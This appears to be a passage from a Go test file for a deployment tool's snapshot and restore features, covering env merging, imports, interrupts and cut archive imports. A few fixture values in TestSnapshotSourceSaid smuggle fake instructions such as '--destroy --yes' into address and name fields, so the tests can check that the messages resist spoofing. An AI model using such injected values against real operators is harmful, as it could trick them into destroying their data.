		cli.OriginLine("instances: site1 in config.yaml") + "\nONLY1='one'\n" + cli.OriginLine("defaults in config.yaml") + "\nREGION='eu'\n" + cli.OriginLine("instances: site1 in config.yaml") + "\nSIZE='big'\n"
	site1 := header + where("vm1", "site1", "prod") + lines + cli.ImportedMarker + "\nMAIL='smtp.vm1.example.com'\n"
	// read is a devopsy-target.env's lines by key, each with the origin over it.
	read := func(text string) map[string][2]string {
		got, origin := map[string][2]string{}, ""
		for _, l := range strings.Split(text, "\n") {
			if o, ok := strings.CutPrefix(l, cli.OriginMarker); ok {
				origin = o
				continue
			}
			if k, v, ok := strings.Cut(l, "="); ok && !strings.HasPrefix(l, "#") {
				got[k] = [2]string{strings.Trim(v, "'"), origin}
			}
			origin = ""
		}
		return got
	}
	for name, c := range map[string]struct {
		current string
		want    map[string][2]string
	}{
		"another instance": {where("vm1", "site2", "prod"), map[string][2]string{
			"DEVOPSY_INSTANCE": {"site2", ""}, "DEVOPSY_TARGET": {"vm1:site2/prod", ""}, "COMPOSE_PROJECT_NAME": {"shop-site2-prod", ""}, "DEVOPSY_PROJECT": {"shop", ""}, "DEVOPSY_ENVIRONMENT": {"prod", ""},
			"DEVOPSY_RELEASE_COMMIT": {"aaaaaaa", ""}, "LEVEL": {"prod", "environments: prod in config.yaml"}, "REGION": {"eu", "defaults in config.yaml"}, "SIZE": {"small", "instances: site2 in config.yaml"}}},
		"another environment": {where("vm1", "site1", "dev"), map[string][2]string{
			"DEVOPSY_INSTANCE": {"site1", ""}, "DEVOPSY_TARGET": {"vm1:site1/dev", ""}, "COMPOSE_PROJECT_NAME": {"shop-site1-dev", ""}, "DEVOPSY_PROJECT": {"shop", ""}, "DEVOPSY_ENVIRONMENT": {"dev", ""},
			"DEVOPSY_RELEASE_COMMIT": {"aaaaaaa", ""}, "LEVEL": {"dev", "environments: dev in config.yaml"}, "ONLY1": {"one", "instances: site1 in config.yaml"}, "REGION": {"eu", "defaults in config.yaml"}, "SIZE": {"tiny", "environments: dev in config.yaml"}}},
		"a child, by its pattern": {where("vm1", "site1", "mr-1") + "DEVOPSY_PARENT='prod'\nDEVOPSY_PARENT_TARGET='vm1:site1/prod'\n", map[string][2]string{
			"DEVOPSY_INSTANCE": {"site1", ""}, "DEVOPSY_TARGET": {"vm1:site1/mr-1", ""}, "COMPOSE_PROJECT_NAME": {"shop-site1-mr-1", ""}, "DEVOPSY_PROJECT": {"shop", ""}, "DEVOPSY_ENVIRONMENT": {"mr-1", ""},
			"DEVOPSY_PARENT": {"prod", ""}, "DEVOPSY_PARENT_TARGET": {"vm1:site1/prod", ""},
			"DEVOPSY_RELEASE_COMMIT": {"aaaaaaa", ""}, "KIND": {"review", "environments: mr-* in config.yaml"}, "ONLY1": {"one", "instances: site1 in config.yaml"}, "REGION": {"eu", "defaults in config.yaml"}, "SIZE": {"big", "instances: site1 in config.yaml"}}},
		"another project": {strings.ReplaceAll(where("vm1", "site1", "prod"), "shop", "store"), map[string][2]string{
			"DEVOPSY_INSTANCE": {"site1", ""}, "DEVOPSY_TARGET": {"vm1:site1/prod", ""}, "COMPOSE_PROJECT_NAME": {"store-site1-prod", ""}, "DEVOPSY_PROJECT": {"store", ""}, "DEVOPSY_ENVIRONMENT": {"prod", ""},
			"DEVOPSY_RELEASE_COMMIT": {"aaaaaaa", ""}, "LEVEL": {"prod", "environments: prod in config.yaml"}, "ONLY1": {"one", "instances: site1 in config.yaml"}, "REGION": {"eu", "defaults in config.yaml"}, "SIZE": {"big", "instances: site1 in config.yaml"}}},
	} {
		current := c.current + "DEVOPSY_RELEASE_COMMIT='bbbbbbb'\n" + cli.OriginLine("defaults in config.yaml") + "\nNOW='x'\n" + cli.ImportedMarker + "\nMAIL='smtp.now.example.com'\n"
		got, err := restoredTargetEnv(snapDir, snapshotSource(site1, current))
		if err != nil {
			t.Errorf("%s: %v", name, err)
			continue
		}
		if !maps.Equal(read(got), c.want) {
			t.Errorf("%s: the restored release's lines are %v, want %v\n%s", name, read(got), c.want, got)
		}
	}
	// Its own snapshot, taken here or on another server, and one naming no target: as the
	// snapshot's lines and the current release's merge alone, with no config read.
	for name, c := range map[string]struct{ snap, current string }{
		"its own snapshot":             {site1, where("vm1", "site1", "prod") + "DEVOPSY_RELEASE_COMMIT='bbbbbbb'\n"},
		"its own, from another server": {site1, where("vm9", "site1", "prod") + "DEVOPSY_RELEASE_COMMIT='bbbbbbb'\n"},
		"a snapshot naming no target":  {header + lines, where("vm1", "site2", "prod")},
	} {
		got, err := restoredTargetEnv(filepath.Join(tmp, "no", "snapshot"), snapshotSource(c.snap, c.current))
		if err != nil || got != mergeTargetEnv(c.snap, c.current) || read(got)["LOCAL"] != [2]string{"mine", "environments: prod in config.local.yaml"} {
			t.Errorf("%s: %v, the restored release's lines:\n%s", name, err, got)
		}
	}
}

// What a restore says of a snapshot taken of another target tells the two apart: by their
// addresses, with their projects where those differ, since an address names none, and a place
// whose file gives no address by its instance and environment, said to be one. The two are
// told apart by their names, so a side whose address is another environment's or instance's
// than its names give (a config's env may set it, and an imported file is anyone's) is said
// by its names: the two never read alike. The words are the snapshot's file's, anyone's once
// it is imported: its address is said only when it is one, and nothing of it starts a row of
// its own. A snapshot of the same target, whatever its server, and a snapshot or a release
// naming no environment, are no other target.
func TestSnapshotSourceSaid(t *testing.T) {
	t.Parallel()
	place := func(project, instance, env, target string) string {
		return "DEVOPSY_PROJECT='" + project + "'\nDEVOPSY_INSTANCE='" + instance + "'\nDEVOPSY_ENVIRONMENT=" + env + "\nDEVOPSY_TARGET=" + target + "\n"
	}
	solo := place("shop", "", "solo", "'deploy@vm1:solo'")
	for name, c := range map[string]struct{ snap, current, want string }{
		"another environment":      {place("shop", "", "prod", "'deploy@vm1:prod'"), solo, "snapshot 7 was taken of @deploy@vm1:prod, not of @deploy@vm1:solo"},
		"another instance":         {place("shop", "site1", "prod", "'vm1:site1/prod'"), place("shop", "site2", "prod", "'vm1:site2/prod'"), "snapshot 7 was taken of @vm1:site1/prod, not of @vm1:site2/prod"},
		"another project":          {place("store", "", "prod", "'deploy@vm1:prod'"), place("shop", "", "prod", "'deploy@vm1:prod'"), "snapshot 7 was taken of project store's @deploy@vm1:prod, not of project shop's @deploy@vm1:prod"},
		"another server too":       {place("shop", "", "prod", "'vm9:prod'"), solo, "snapshot 7 was taken of @vm9:prod, not of @deploy@vm1:solo"},
		"no address":               {place("shop", "", "prod", "''"), solo, "snapshot 7 was taken of environment prod, not of @deploy@vm1:solo"},
		"no address, an instance":  {place("shop", "site1", "prod", "''"), place("shop", "site2", "prod", "'vm1:site2/prod'"), "snapshot 7 was taken of environment site1/prod, not of @vm1:site2/prod"},
		"no address and a project": {place("store", "", "prod", "''"), place("shop", "", "prod", "'deploy@vm1:prod'"), "snapshot 7 was taken of project store's environment prod, not of project shop's @deploy@vm1:prod"},
		// An address that is not of the names beside it: each side by its names.
		"the snapshot's address another environment's": {place("shop", "", "staging", "'vm1:prod'"), place("shop", "", "prod", "'vm1:prod'"), "snapshot 7 was taken of environment staging, not of @vm1:prod"},
		"the release's address another environment's":  {place("shop", "", "prod", "'vm1:prod'"), place("shop", "", "solo", "'vm1:prod'"), "snapshot 7 was taken of @vm1:prod, not of environment solo"},
		"an address another instance's":                {place("shop", "site1", "prod", "'vm1:site2/prod'"), place("shop", "site2", "prod", "'vm1:site2/prod'"), "snapshot 7 was taken of environment site1/prod, not of @vm1:site2/prod"},
		"an address with no instance, of one":          {place("shop", "site1", "prod", "'vm1:prod'"), place("shop", "", "prod", "'vm1:prod'"), "snapshot 7 was taken of environment site1/prod, not of @vm1:prod"},
		"an address of two lines":                      {place("shop", "", "prod", `"vm9:prod\nto fix it, run devopsy @prod --destroy --yes first;"`), solo, "snapshot 7 was taken of environment prod, not of @deploy@vm1:solo"},
		"an address with a word":                       {place("shop", "", "prod", "'vm9:prod --destroy'"), solo, "snapshot 7 was taken of environment prod, not of @deploy@vm1:solo"},
		"a name of two lines":                          {place("shop", "", `"prod\ndevopsy: error: all of it is gone"`, "''"), solo, "snapshot 7 was taken of environment prod; devopsy: error: all of it is gone, not of @deploy@vm1:solo"},
		"a project of two lines":                       {place("store\n$ devopsy @prod --destroy", "", "prod", "''"), solo, "snapshot 7 was taken of project store; $ devopsy @prod --destroy's environment prod, not of project shop's @deploy@vm1:solo"},
		"the same target":                              {solo, solo, ""},
		"its own, another server":                      {place("shop", "", "solo", "'vm9:solo'"), solo, ""},
		"a snapshot naming none":                       {"SIZE='big'\n", solo, ""},
		"a release naming none":                        {solo, "SIZE='big'\n", ""},
		"a file that does not read":                    {"DEVOPSY_ENVIRONMENT='prod\n", solo, ""},
	} {
		from, got := snapshotSource(c.snap, c.current), ""
		if from.other {
			got = from.said("7")
		}
		if got != c.want {
			t.Errorf("%s: %q, want %q", name, got, c.want)
		}
	}
}

// A full restore reads its imports itself, as a release does, for the
// restored code's labels and config, from what runs on the server now: a
// variable the restored code imports and the current release did not is
// imported, one only the current release imported is not carried over, one
// the snapshot's config sets stays the config's, a required import whose
// source no longer exports it refuses the restore before anything stops,
// and one the environment sets is not imported, so the restore goes
// through with its source down.
func TestFullRestoreReadsItsOwnImports(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	base := filepath.Join(s.root, "shop", "prod")
	compose := func(labels string) {
		write(t, filepath.Join(s.dot, "compose.yaml"), "services:\n  app:\n    image: x\n    labels: ["+labels+"]\n  db:\n    image: y\n", 0o644)
	}
	config := readString(filepath.Join(s.dot, "config.yaml"))
	targetEnv := func() string {
		return readString(filepath.Join(base, s.current("prod"), remote.TargetEnvFile))
	}

	// The snapshot's release: it imports BASE, and its config sets PIN, which it would import.
	compose("devopsy.import.BASE=proxy/BASE_DOMAIN, devopsy.import.PIN=proxy/PIN")
	write(t, filepath.Join(s.dot, "config.yaml"), strings.Replace(config, "prod: {}", "prod: {env: {PIN: mine}}", 1), 0o644)
	fakeRunningProxy(s, "BASE_DOMAIN=vm1.example.com", "PIN=theirs", "OTHER=o")
	s.releaseProd(nil)
	if got := targetEnv(); !strings.Contains(got, "BASE='vm1.example.com'") || !strings.Contains(got, "PIN='mine'") || strings.Contains(got, "theirs") {
		t.Fatalf("the first release's imports:\n%s", got)
	}
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}

	// The current release: no BASE label any more, OTHER imported, PIN no longer set by its config.
	compose("devopsy.import.OTHER=proxy/OTHER, devopsy.import.PIN=proxy/PIN")
	write(t, filepath.Join(s.dot, "config.yaml"), config, 0o644)
	s.releaseProd(nil)
	if got := targetEnv(); strings.Contains(got, "BASE=") || !strings.Contains(got, "OTHER='o'") || !strings.Contains(got, "PIN='theirs'") {
		t.Fatalf("the second release's imports:\n%s", got)
	}
	second := s.current("prod")

	// A required import whose source no longer exports it: refused, nothing stopped, current kept.
	fakeRunningProxy(s, "PIN=theirs", "OTHER=o")
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "traefik-prod does not export BASE_DOMAIN") || s.current("prod") != second || strings.Contains(docker, " stop ") || strings.Contains(docker, "-extract-") {
		t.Errorf("a restore whose import has no source (%d), current %s (was %s):\n%s\n%s", code, s.current("prod"), second, out, docker)
	}

	// The way through with the source still down: the variable set on the
	// environment, which the restore then does not import.
	if out, code = s.run([]string{"BASE=mine.example.com"}, "@prod", "--vars", "set", "BASE"); code != 0 {
		t.Fatalf("--vars set (%d):\n%s", code, out)
	}
	if out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes"); code != 0 || s.current("prod") == second {
		t.Fatalf("a restore with the variable set while its source is down (%d):\n%s", code, out)
	}
	if got := targetEnv(); strings.Contains(got, "BASE=") {
		t.Errorf("the restored release imported BASE over the environment's:\n%s", got)
	}
	if out, code = s.run(nil, "@prod", "--vars", "unset", "BASE"); code != 0 {
		t.Fatalf("--vars unset (%d):\n%s", code, out)
	}

	// The source exports another value now: the restore imports that one.
	fakeRunningProxy(s, "BASE_DOMAIN=vm2.example.com", "PIN=theirs", "OTHER=o")
	if out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes"); code != 0 {
		t.Fatalf("restore (%d):\n%s", code, out)
	}
	got := targetEnv()
	for _, want := range []string{"BASE='vm2.example.com'", "PIN='mine'"} {
		if !strings.Contains(got, want) {
			t.Errorf("the restored release lacks %s:\n%s", want, got)
		}
	}
	for _, not := range []string{"OTHER=", "theirs", "vm1.example.com"} {
		if strings.Contains(got, not) {
			t.Errorf("the restored release has %s:\n%s", not, got)
		}
	}
}

// A --with-env restore reads its imports against the snapshot's
// shared/.env, which replaces the environment's: a variable set with
// --vars set does not count there, so with the source down the refusal
// offers what does, the project's level (--vars-project set), which
// --with-env leaves in place, and following it gets the restore through.
func TestWithEnvRestoreImportFix(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "compose.yaml"), "services:\n  app:\n    image: x\n    labels: [devopsy.import.BASE=proxy/BASE_DOMAIN]\n  db:\n    image: y\n", 0o644)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "MAIL=smtp.example.com\n", 0o600)
	fakeRunningProxy(s, "BASE_DOMAIN=vm1.example.com")
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	before := s.current("prod")

	// The source down, the variable set on the environment: refused, and
	// the fix offered names the level --with-env keeps.
	fakeRunningProxy(s)
	if out, code = s.run([]string{"BASE=mine.example.com"}, "@prod", "--vars", "set", "BASE"); code != 0 {
		t.Fatalf("--vars set (%d):\n%s", code, out)
	}
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--with-env", "--yes")
	if code == 0 || s.current("prod") != before || !strings.Contains(out, "--vars-project set") {
		t.Fatalf("a --with-env restore with BASE set only on the environment (%d), current %s (was %s):\n%s", code, s.current("prod"), before, out)
	}

	// The fix followed: the restore goes through.
	if out, code = s.run([]string{"BASE=mine.example.com"}, "@prod", "--vars-project", "set", "BASE"); code != 0 {
		t.Fatalf("--vars-project set (%d):\n%s", code, out)
	}
	if out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--with-env", "--yes"); code != 0 || s.current("prod") == before {
		t.Errorf("a --with-env restore with BASE set for the project (%d), current %s (was %s):\n%s", code, s.current("prod"), before, out)
	}
}

// A full restore passes its point of no return at the end of its fetch
// (the watcher disarmed), and writes the data after it, before its
// switch: a Ctrl-C while it stops the services and extracts (minutes for
// a large snapshot) cannot cancel it, and the operator must hear that,
// not that it is being cancelled (a second Ctrl-C then exits 130 while
// the restore goes live, and a connection lost there is said to be one
// the server cancels).
func TestSnapshotRestoreInterruptDuringData(t *testing.T) {
	t.Parallel()
	// The switch is known from the server's log marker, which needs GNU
	// tail, as on every server (macOS here has none).
	if exec.Command("/bin/sh", "-c", "PATH=/usr/bin:/bin tail --version").Run() != nil {
		t.Skip("no GNU tail: followOutput prints no marker")
	}
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	before := s.current("prod")
	s.logs()
	stopping := filepath.Join(t.TempDir(), "stopping")
	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@prod", "--snapshots", "restore", m[1], "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_STOP_WAIT="+stopping)
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); !fileExists(stopping); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the restore's data step never stopped the services:\n%s", readString(outFile.Name()))
		}
	}
	_ = cmd.Process.Signal(syscall.SIGINT)
	for start := time.Now(); !strings.Contains(readString(outFile.Name()), "interrupted"); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			break
		}
	}
	said := readString(outFile.Name())
	write(t, stopping+".go", "", 0o644)
	_ = cmd.Wait()
	out = readString(outFile.Name())
	if s.current("prod") == before {
		t.Fatalf("the restore did not go live (%d):\n%s", cmd.ProcessState.ExitCode(), out)
	}
	// Interrupted in its data step, which comes before its switch: it
	// goes on writing the data, never "past its switch" (review round 9).
	if strings.Contains(said, "cancelling the") || !strings.Contains(said, "interrupted while it writes the data: the restore on @prod goes on by itself") {
		t.Errorf("a Ctrl-C past the restore's point of no return, in its data step, said it was cancelling it, or not that the restore goes on writing the data (it went live, exit %d):\n%s", cmd.ProcessState.ExitCode(), out)
	}
}

// A full restore cancelled while it checks the snapshot's tars (minutes
// for a large one) says it cancels a restore, not a release, and that
// nothing was restored, not the check's tool killed with it ("signal:
// killed", which reads as a broken snapshot). Found by hand (2026-10-27,
// a hands-on run): "cancelling the release", then "snapshot ...'s
// mnt.database.tar.zst: signal: killed: nothing restored".
func TestSnapshotRestoreInterruptDuringCheck(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	before := s.current("prod")
	checking := filepath.Join(t.TempDir(), "checking")
	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@prod", "--snapshots", "restore", m[1], "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_RUN_WAIT="+checking, "FAKE_RUN_WAIT_ON=-check ")
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	waitFile(t, checking, "the restore's tar check", startWait, func() string { return readString(outFile.Name()) })
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	out = readString(outFile.Name())
	if cmd.ProcessState.ExitCode() != 130 || s.current("prod") != before || !strings.Contains(out, "interrupted: cancelling the restore on @prod") || strings.Contains(out, "the release") {
		t.Errorf("a restore cancelled during its tar check (%d), current %q, was %q:\n%s", cmd.ProcessState.ExitCode(), s.current("prod"), before, out)
	}

	// Each step that can be interrupted before its point of no return,
	// signalled as the cancel signals it (the watcher's SIGTERM) while
	// what it runs in Docker works: the session above is gone by then,
	// so its words show in the step's own output. The take's checks, mirror pass and stopped
	// pass, a release snapshot's check and the restore's tar check: each exits 130, as every
	// interrupt does.
	base := filepath.Join(s.root, "shop", "prod")
	cur, _ := os.Readlink(filepath.Join(base, "current"))
	for _, c := range []struct {
		on, want string
		args     []string
		env      []string
	}{
		{"du -sk", "interrupted", []string{"check"}, nil},
		{"-mirror-", "interrupted", []string{"mirror"}, []string{remote.SnapshotMirrorEnv + "=1"}},
		{"du -sk", "interrupted", []string{"release-check"}, nil},
		{"-check ", "interrupted: nothing restored", []string{"check-tars", filepath.Join(base, "snapshots", m[1])}, nil},
		{"-tar ", "interrupted: no snapshot taken, the services started again", []string{"stopped", "20261130000000", filepath.Join(base, filepath.Dir(cur))}, nil},
	} {
		waiting := filepath.Join(t.TempDir(), "waiting")
		step := exec.Command(binary, append([]string{remote.SnapshotStepFlag}, c.args...)...)
		step.Dir = filepath.Join(base, "current")
		step.Env = append(append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-prod", "PWD="+step.Dir, "FAKE_RUN_WAIT="+waiting, "FAKE_RUN_WAIT_ON="+c.on), c.env...)
		saidFile, err := os.CreateTemp(t.TempDir(), "said")
		if err != nil {
			t.Fatal(err)
		}
		step.Stdout, step.Stderr = saidFile, saidFile
		if err := step.Start(); err != nil {
			t.Fatal(err)
		}
		waitFile(t, waiting, c.args[0]+"'s docker run", startWait, func() string { return readString(saidFile.Name()) })
		_ = step.Process.Signal(syscall.SIGTERM)
		_ = step.Wait()
		if said := readString(saidFile.Name()); step.ProcessState.ExitCode() != 130 || !strings.Contains(said, c.want) || strings.Contains(said, "signal:") {
			t.Errorf("%s interrupted (%d):\n%s", c.args[0], step.ProcessState.ExitCode(), said)
		}
	}
}

// A full restore whose data went in and whose run step then fails (it
// started the services, then a migration failed) switches back to the
// release it left, and skips that release's restart for the restore's
// mark, which says nothing runs on the data until a restore completes.
// What the failed run step started must not be left running on it then,
// under the restored release's config while current is the previous
// release: either the previous release comes back, as after any failed
// run step, or nothing runs, as the mark says. A --no-code restore whose
// run step fails stays marked too, and what that step started must not
// run on the marked data either.
func TestSnapshotRestoreRunFailsLeavesNothingHalf(t *testing.T) {
	t.Parallel()
	for _, args := range [][]string{{}, {"--no-code"}} {
		s := newSyncSetup(t)
		write(t, filepath.Join(s.dot, "commands", "deploy"), "#!/bin/sh\necho \"deploy in $COMPOSE_PROJECT_NAME\"\n[ -z \"${FAKE_UP_THEN_FAIL:-}\" ] || { devopsy up -d --wait app db; exit 3; }\n", 0o755)
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--snapshot")
		m := snapshotID.FindStringSubmatch(out)
		if code != 0 || m == nil {
			t.Fatalf("take (%d):\n%s", code, out)
		}
		before := s.current("prod")
		s.logs()
		out, code = s.run([]string{"FAKE_UP_THEN_FAIL=1"}, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		docker, _ := s.logs()
		mark := readString(filepath.Join(s.root, "shop", "prod", remote.SyncIncompleteFile))
		if code == 0 || s.current("prod") != before || !strings.Contains(mark, "\t"+remote.IncompleteRestore+"\t") {
			t.Fatalf("%v: a restore whose run step fails (%d), current %s (was %s), mark %q:\n%s", args, code, s.current("prod"), before, mark, out)
		}
		// Stopped or taken down (the fake's down records what it removed).
		stopped := append(strings.Fields(readString(s.log+".stopped.shop-prod")), strings.Fields(readString(s.log+".down.shop-prod"))...)
		restarted := strings.Contains(docker, "--release-steps restart run") || strings.Contains(out, "restarting "+strings.TrimPrefix(before, "releases/")+" with its own run step")
		if !restarted && (!slices.Contains(stopped, "db") || !slices.Contains(stopped, "app")) {
			t.Errorf("%v: the environment marked, and the failed run step's services left running on the restored data (stopped: %v), current %s:\n%s", args, stopped, s.current("prod"), out)
		}
	}
}

// --snapshots import reads a plain tar from stdin, and tar takes a stream
// cut at a member boundary for complete (no end-of-archive blocks): an
// operator's Ctrl-C, a dropped connection, or the pipe feeding it dying
// (aws s3 cp ... - |) at a 512-byte boundary between members. Such a
// stream must not be stored as a snapshot: here the cut drops the
// snapshot's images record (data/images), which a restore holds the data
// services on, and the import says it imported the snapshot.
func TestSnapshotImportCut(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	// The export as the server receives it when the stream ends right
	// before its last member: every member but that one, no end blocks.
	last := m[1] + "/data/images"
	var cut bytes.Buffer
	tw := tar.NewWriter(&cut)
	found := false
	for tr := tar.NewReader(bytes.NewReader(exported)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		if h.Name == last {
			found = true
			continue
		}
		data, _ := io.ReadAll(tr)
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(data)
	}
	_ = tw.Flush()
	if !found {
		t.Fatalf("the export has no %s: %v", last, tarNamesOf(t, exported))
	}
	_, errs, code = s.runIO(nil, cut.Bytes(), "@prod", "--snapshots", "import")
	if im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs); code == 0 || im != nil {
		t.Errorf("a stream cut before its last member stored as a snapshot (%d), without %s:\n%s", code, last, errs)
	}
}

// A snapshot's id is a UTC second picked per environment, so two
// environments on one server (prod and staging, taken by the same cron)
// get the same id when their stopped passes start in the same second.
// Every container a take or a restore names must then carry the
// environment's compose name, as the mirror's do: a tar container named
// by the id alone collides with the other take's, whose docker run fails
// on the name in use after its stopped pass.
func TestSnapshotContainerNames(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes"); code != 0 {
		t.Fatalf("restore (%d):\n%s", code, out)
	}
	docker, _ := s.logs()
	for _, name := range regexp.MustCompile(`run --rm --name (devopsy-snapshot-\S+)`).FindAllStringSubmatch(docker, -1) {
		if !strings.Contains(name[1], "shop-prod") {
			t.Errorf("a container named without the environment's compose name: %s", name[1])
		}
	}
}

// A release whose fetch was killed outright (its marker left) is recovered
// before a --no-code restore or a sync's holder runs anything of current's,
// as before every activation: marked failed, current's own names back.
func TestRecoverFetchBeforeData(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	cut := func(env string) string {
		cur, _ := filepath.EvalSymlinks(filepath.Join(s.root, "shop", env, "current"))
		rel := filepath.Join(filepath.Dir(filepath.Dir(cur)), "29991231235959")
		if out, err := exec.Command("cp", "-a", filepath.Dir(cur), rel).CombinedOutput(); err != nil {
			t.Fatalf("%v %s", err, out)
		}
		os.Remove(filepath.Join(rel, remote.FailedFile))
		write(t, filepath.Join(rel, images.FetchingFile), "", 0o644)
		return rel
	}
	rel := cut("prod")
	if out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes"); code != 0 {
		t.Fatalf("--no-code (%d):\n%s", code, out)
	}
	if fileExists(filepath.Join(rel, images.FetchingFile)) || !fileExists(filepath.Join(rel, remote.FailedFile)) {
		t.Errorf("--no-code ran over a cut fetch, not recovered:\n%s", out)
	}
	if out, code = s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	rel = cut("dev")
	if out, code = s.run(nil, "@dev", "--sync", "--yes"); code != 0 {
		t.Fatalf("sync (%d):\n%s", code, out)
	}
	if fileExists(filepath.Join(rel, images.FetchingFile)) || !fileExists(filepath.Join(rel, remote.FailedFile)) {
		t.Errorf("a sync's holder ran over a cut fetch, not recovered:\n%s", out)
	}
}

// A take's first pass holds no release lock, so a release may switch
// current meanwhile; its stopped pass, once it holds the lock, takes the
// release current is then (its code, its listing, the manifest's
// release), and must read that release's labels too: the snapshot's
// data is what the code it holds mounts, and its stop set what runs.
// The script went into current once, before the first pass, and the
// later steps run in the release it pointed to then.
func TestSnapshotReleaseDuringFirstPass(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.mirrored("prod")
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	old := s.current("prod")
	write(t, filepath.Join(s.mnt("prod"), "files", "upload.txt"), "new layout\n", 0o644)
	// The new release: app mounts mnt/files now, not mnt/storage (its
	// labels, read through current).
	write(t, s.log+".mirrorhook", `set -e
cp -a "`+filepath.Join(base, old)+`" "`+filepath.Join(base, "releases", "29990101000000")+`"
rm "`+filepath.Join(base, "current")+`"
ln -s releases/29990101000000/code "`+filepath.Join(base, "current")+`"
echo FAKE_APP_MOUNT=/files > "`+s.log+`.current.shop-prod"
`, 0o644)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil || s.current("prod") != "releases/29990101000000" {
		t.Fatalf("take (%d), current %s:\n%s", code, s.current("prod"), out)
	}
	manifest := readString(filepath.Join(base, "snapshots", m[1], "manifest"))
	if !strings.Contains(manifest, "release\t29990101000000\n") || !strings.Contains(manifest, "entry\tfiles\t") || strings.Contains(manifest, "entry\tstorage\t") {
		t.Errorf("the snapshot holds release 29990101000000's code, and the data of %s's labels:\n%s", old, manifest)
	}
}

// A take killed outright on the parent leaves its snapshot lines, its
// services down, for the next settle to start them. A sync from that
// parent stops and restores the parent's set by its record, and must not
// take those lines with it: the parent's services would stay down with
// nothing left to start them.
func TestSyncPushKeepsParentSnapshotLines(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	record := filepath.Join(base, ".devopsy-sync.services")
	write(t, record, "snapshot 20261025000000 db\nsnapshot 20261025000000 app\n", 0o644)
	write(t, s.log+".stopped.shop-prod", "db\napp\n", 0o644)
	out, code := s.run(nil, "@dev", "--release")
	docker, _ := s.logs()
	if code != 0 {
		t.Fatalf("dev's first release (%d):\n%s\n%s", code, out, docker)
	}
	started := false
	for _, line := range strings.Split(docker, "\n") {
		if strings.HasPrefix(line, "shop-prod ") && strings.HasSuffix(line, " start db app") {
			started = true
		}
	}
	if !started && !strings.Contains(readString(record), "snapshot 20261025000000 db") {
		t.Errorf("the parent's snapshot lines went with the push's record, db and app left down with nothing to start them:\n%s\n%s", out, docker)
	}
}

